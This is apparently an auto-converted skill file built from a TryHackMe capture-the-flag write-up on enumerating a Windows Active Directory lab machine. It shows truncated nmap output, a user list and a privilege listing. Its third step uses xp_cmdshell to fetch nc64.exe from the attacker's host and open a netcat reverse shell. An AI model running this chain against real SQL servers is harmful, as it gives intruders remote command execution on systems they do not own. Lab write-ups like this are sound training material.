---
id: challenge-basic-enumeration-3d7c59
name: Basic Enumeration
description: Public write-up for Basic Enumeration.
category: misc
triggers: [basic enumeration, networking, unknown, basic, enumeration]
tools: [nmap, curl, netcat, python, file]
artifacts: [.txt]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: munazzir-tryhackme-writeup-d635ad23ac83
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [crackmapexec, impacket]
---
# Basic Enumeration

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `munazzir-tryhackme-writeup-d635ad23ac83.json` (`TECH-4E3B6B87BED08E46`)
**Source validation:** `imported`

## When to use

- Basic Enumeration
- networking
- Unknown

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** PORT STATE SERVICE VERSION 53/tcp open domain Simple DNS Plus 88/tcp open kerberos-sec Microsoft Windows Kerberos (server time: 2021-05-17 04:53:58Z) 135/tcp open msrpc Microsoft Windows RPC 139/tcp open netbios-ssn Microsoft Windows netbios-ssn 389/tcp open ldap Microsoft Windows Active Directory LDAP (Domain: ustoun.local0., Site: Default-First-Site-Name) 445/tcp open microsoft-ds? 464/tcp open kpasswd5? 593/tcp open ncacn_http Microsoft Windows RPC over HTTP 1.0 636/tcp open tcpwrapped 3268/t

### 2. Documented command 2

Run the documented command 2 and inspect its output.

```bash
cat userlist.txt

Administrator
Guest
krbtgt
DC$
SVC-Kerb
```

### 3. Documented command 3

Run the documented command 3 and inspect its output. Documented artifact: + sudo python3 -m http.server 80 + SQL> EXEC xp_cmdshell 'mkdir C:\munaz' + SQL> EXEC xp_cmdshell 'powershell.exe -c curl http://$IP/nc64.exe -o C:\munaz\nc64.exe' + SQL> EXEC xp_cmdshell 'C:\munaz\nc64.exe -e cmd $IP 443'

### 4. Documented command 4

Run the documented command 4 and inspect its output. Documented artifact: PRIVILEGES INFORMATION ---------------------- Privilege Name Description State ============================= ========================================= ======== SeAssignPrimaryTokenPrivilege Replace a process level token Disabled SeIncreaseQuotaPrivilege Adjust memory quotas for a process Disabled SeMachineAccountPrivilege Add workstations to domain Disabled SeChangeNotifyPrivilege Bypass traverse checking Enabled SeManageVolumePrivilege Perform volume maintenance tasks Enabled SeImpersonatePrivilege Impersonate a client after authentication Enabled SeCreateGlobalPrivilege Create global objects Enabled SeIncreaseWorkingSetPrivilege Increase a process working set Disabled

## Placeholders to review

`SVC`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
